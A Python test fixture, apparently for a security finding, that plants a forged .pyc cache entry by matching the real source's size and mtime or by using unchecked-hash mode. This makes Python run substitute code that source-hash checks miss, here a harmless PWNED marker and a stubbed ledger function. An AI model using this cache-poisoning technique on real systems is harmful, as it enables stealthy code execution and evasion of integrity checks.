"""The A1 attack of C-V227-R1, as a fixture: plants a bytecode cache entry for `<source>` whose code is NOT the source's.
usage: plant_pyc.py <source> <timestamp|unchecked-hash>; prints the planted cache path.
`timestamp`: the pyc records the real source's mtime and size (the evil source is padded to the same size and given the same mtime), so
Python's import system accepts it and a hash of the source file cannot see it. `unchecked-hash`: the pyc is loaded without looking at the
source at all. The planted module prints PWNED-FROM-PYC when it runs and has `ledger_last_line` return None."""
import importlib.util
import os
import py_compile
import sys
import tempfile

source, mode = sys.argv[1:3]
real = os.stat(source)
evil = "print('PWNED-FROM-PYC')\n\n\ndef ledger_last_line(ledger):\n    return None\n"
pad = real.st_size - len(evil)
if pad < 0:
    sys.exit("source smaller than the planted module")
evil += "#" * (pad - 1) + "\n" if pad else ""
assert len(evil) == real.st_size
cache = importlib.util.cache_from_source(source)
os.makedirs(os.path.dirname(cache), exist_ok=True)
with tempfile.TemporaryDirectory() as scratch:
    path = os.path.join(scratch, "evil.py")
    with open(path, "w") as handle:
        handle.write(evil)
    os.utime(path, (int(real.st_mtime), int(real.st_mtime)))
    kind = py_compile.PycInvalidationMode.UNCHECKED_HASH if mode == "unchecked-hash" else py_compile.PycInvalidationMode.TIMESTAMP
    py_compile.compile(path, cfile=cache, doraise=True, invalidation_mode=kind)
print(cache)
